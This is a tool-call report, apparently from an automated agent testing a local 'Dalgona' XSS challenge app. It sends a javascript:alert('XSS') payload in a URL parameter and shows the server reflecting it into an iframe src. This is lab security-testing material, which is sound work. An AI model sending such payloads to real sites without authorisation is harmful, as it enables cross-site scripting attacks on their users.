# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Identifier**: test_javascript_protocol
- **Call ID**: 3EfTlYglPg1aXYbcDo3gDJFohT5

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: javascript
method: GET
query-params: url=javascript:alert('XSS')
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32867/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32867/page)
[info] request packet (212 bytes):
GET /page?url=javascript%3Aalert%28%27XSS%27%29 HTTP/1.1
Host: 127.0.0.1:32867
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32867 is open
[info] dns: 180ns, connect: 205.88µs, server: 273.893453ms, total: 274.851257ms
[info] response: HTTP/1.0 200 OK (body size: 970)
[info] response packet [size:1125] saved to /home/djx/yakit-projects/temp/http-response-979466634.txt
[info] response packet (1125 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 10:26:15 GMT
Content-Length: 970


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss2.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">

                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=url placeholder="Enter the URL you want to visit...">
                    <iframe src="javascript:alert('XSS')"></iframe>
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: javascript
[info] keyword match:
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  24 |                     <input type=text name=url placeholder="Enter the URL you want to visit...">
  25 >                     <iframe src="javascript:alert('XSS')"></iframe>
                                         ^~~~~~~~~~~                      
  26 |                 </form>
  27 |             </div>
  28 |         </div>

``````````

## STDERR

(empty)
